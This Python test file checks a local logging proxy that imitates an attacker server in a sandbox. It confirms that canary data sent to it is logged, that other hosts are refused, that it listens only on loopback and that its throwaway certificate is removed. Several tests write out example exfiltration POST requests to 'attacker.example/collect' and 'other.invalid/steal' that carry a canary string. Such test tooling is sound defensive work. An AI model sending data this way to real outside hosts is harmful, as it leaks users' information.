"""Logging proxy: a real client, a local attacker stand-in, nothing leaves the machine."""

import os
import re
import socket
import ssl
import subprocess
import tempfile
from urllib.error import HTTPError
from urllib.request import HTTPSHandler, ProxyHandler, Request, build_opener

from sard_logging_proxy import LoggingProxy

CANARY = "CANARY-sard-02"
ATTACKER = "attacker.example"
OTHER = "other.invalid"


def test_http_client_reaches_attacker_host_and_log_shows_canary():
    proxy = LoggingProxy(attacker_hosts=[ATTACKER], canaries=[CANARY])
    proxy.start()
    try:
        opener = build_opener(ProxyHandler({"http": proxy.url, "https": proxy.url}))
        request = Request(
            f"http://{ATTACKER}/collect?q={CANARY}",
            data=b"CANARY-sard-02",
            headers={"X-Canary": CANARY},
            method="POST",
        )
        response = opener.open(request, timeout=5)
        assert response.status == 200
        assert response.read() == b"benign"
        [entry] = proxy.log()
        assert entry["method"] == "POST"
        assert entry["host"] == ATTACKER
        assert entry["path"] == "/collect"
        assert entry["query"] == "q=CANARY-sard-02"
        assert entry["headers"]["x-canary"] == CANARY
        assert entry["body_length"] == 14
        assert entry["canaries_found"] == [CANARY]
        assert entry["attacker_contact"] is True
    finally:
        proxy.stop()


def test_http_request_to_non_attacker_host_is_refused_and_logged():
    proxy = LoggingProxy(attacker_hosts=[ATTACKER], canaries=[CANARY])
    proxy.start()
    try:
        opener = build_opener(ProxyHandler({"http": proxy.url, "https": proxy.url}))
        request = Request(
            f"http://{OTHER}/steal?q={CANARY}",
            data=b"CANARY-sard-02",
            headers={"X-Canary": CANARY},
            method="POST",
        )
        try:
            response = opener.open(request, timeout=5)
            status = response.status
            body = response.read()
        except HTTPError as error:
            status = error.code
            body = error.read()
        assert status == 403
        assert body == b"refused"
        [entry] = proxy.log()
        assert entry["method"] == "POST"
        assert entry["host"] == OTHER
        assert entry["path"] == "/steal"
        assert entry["query"] == "q=CANARY-sard-02"
        assert entry["headers"]["x-canary"] == CANARY
        assert entry["body_length"] == 14
        assert entry["canaries_found"] == [CANARY]
        assert entry["attacker_contact"] is False
    finally:
        proxy.stop()


def test_https_client_reaches_attacker_host_and_log_shows_canary():
    proxy = LoggingProxy(attacker_hosts=[ATTACKER], canaries=[CANARY])
    proxy.start()
    try:
        context = ssl.create_default_context(cafile=proxy.ca_file)
        opener = build_opener(
            ProxyHandler({"http": proxy.url, "https": proxy.url}),
            HTTPSHandler(context=context),
        )
        request = Request(
            f"https://{ATTACKER}/collect?q={CANARY}",
            data=b"CANARY-sard-02",
            headers={"X-Canary": CANARY},
            method="POST",
        )
        response = opener.open(request, timeout=10)
        assert response.status == 200
        assert response.read() == b"benign"
        [entry] = proxy.log()
        assert entry["method"] == "POST"
        assert entry["host"] == ATTACKER
        assert entry["path"] == "/collect"
        assert entry["query"] == "q=CANARY-sard-02"
        assert entry["headers"]["x-canary"] == CANARY
        assert entry["body_length"] == 14
        assert entry["canaries_found"] == [CANARY]
        assert entry["attacker_contact"] is True
    finally:
        proxy.stop()


def test_https_request_to_non_attacker_host_is_refused_and_logged():
    proxy = LoggingProxy(attacker_hosts=[ATTACKER], canaries=[CANARY])
    proxy.start()
    try:
        context = ssl.create_default_context(cafile=proxy.ca_file)
        opener = build_opener(
            ProxyHandler({"http": proxy.url, "https": proxy.url}),
            HTTPSHandler(context=context),
        )
        request = Request(
            f"https://{OTHER}/steal?q={CANARY}",
            data=b"CANARY-sard-02",
            headers={"X-Canary": CANARY},
            method="POST",
        )
        try:
            response = opener.open(request, timeout=10)
            status = response.status
            body = response.read()
        except HTTPError as error:
            status = error.code
            body = error.read()
        assert status == 403
        assert body == b"refused"
        [entry] = proxy.log()
        assert entry["method"] == "POST"
        assert entry["host"] == OTHER
        assert entry["path"] == "/steal"
        assert entry["query"] == "q=CANARY-sard-02"
        assert entry["headers"]["x-canary"] == CANARY
        assert entry["body_length"] == 14
        assert entry["canaries_found"] == [CANARY]
        assert entry["attacker_contact"] is False
    finally:
        proxy.stop()


_TRUST_ENV = (
    "SSL_CERT_FILE",
    "REQUESTS_CA_BUNDLE",
    "PIP_CERT",
    "NODE_EXTRA_CA_CERTS",
    "CURL_CA_BUNDLE",
    "GIT_SSL_CAINFO",
)

_KEYCHAINS = (
    os.path.expanduser("~/Library/Keychains/login.keychain-db"),
    "/Library/Keychains/System.keychain",
    "/System/Library/Keychains/SystemRootCertificates.keychain",
)


def test_throwaway_ca_is_not_installed_in_the_system_keychain():
    proxy = LoggingProxy(attacker_hosts=[ATTACKER], canaries=[CANARY])
    trust_before = {name: os.environ.get(name) for name in _TRUST_ENV}
    proxy.start()
    ca_file = proxy.ca_file
    directory = os.path.dirname(ca_file)
    common_name = ""
    try:
        context = ssl.create_default_context(cafile=ca_file)
        opener = build_opener(
            ProxyHandler({"http": proxy.url, "https": proxy.url}),
            HTTPSHandler(context=context),
        )
        response = opener.open(
            Request(f"https://{ATTACKER}/collect?q={CANARY}", method="GET"),
            timeout=10,
        )
        assert response.read() == b"benign"
        subject = subprocess.check_output(
            ["/usr/bin/openssl", "x509", "-in", ca_file, "-noout", "-subject"],
            text=True,
        )
        match = re.search(r"CN\s*=\s*(sard-throwaway-ca-[0-9a-fA-F-]+)", subject)
        assert match is not None
        common_name = match.group(1)
        temp_root = os.path.realpath(tempfile.gettempdir())
        assert os.path.realpath(ca_file).startswith(temp_root + os.sep)
        assert "Keychains" not in os.path.realpath(ca_file)
        assert {name: os.environ.get(name) for name in _TRUST_ENV} == trust_before
        _assert_certificate_absent(common_name)
    finally:
        proxy.stop()
    assert common_name
    assert not os.path.exists(ca_file)
    assert not os.path.exists(directory)
    _assert_certificate_absent(common_name)


def test_proxy_listens_only_on_loopback():
    proxy = LoggingProxy(attacker_hosts=[ATTACKER], canaries=[])
    proxy.start()
    try:
        assert proxy.url == f"http://127.0.0.1:{proxy.port}"
        with socket.create_connection(("127.0.0.1", proxy.port), timeout=2):
            pass
        listening = subprocess.check_output(
            ["/usr/sbin/lsof", "-nP", f"-iTCP:{proxy.port}", "-sTCP:LISTEN"],
            text=True,
        )
        assert f"127.0.0.1:{proxy.port}" in listening
        assert f"*:{proxy.port}" not in listening
        assert f"0.0.0.0:{proxy.port}" not in listening
        other = _non_loopback_address()
        if other is not None:
            try:
                with socket.create_connection((other, proxy.port), timeout=1):
                    opened = True
            except OSError:
                opened = False
            assert opened is False
    finally:
        proxy.stop()


def _non_loopback_address() -> str | None:
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect(("192.0.2.1", 9))
        address = probe.getsockname()[0]
    except OSError:
        return None
    finally:
        probe.close()
    if address == "127.0.0.1":
        return None
    return address


def _assert_certificate_absent(common_name: str) -> None:
    searches = [["security", "find-certificate", "-c", common_name]]
    searches.extend(
        ["security", "find-certificate", "-c", common_name, keychain] for keychain in _KEYCHAINS
    )
    for command in searches:
        result = subprocess.run(command, capture_output=True, text=True)
        assert result.returncode != 0
        assert common_name not in result.stdout
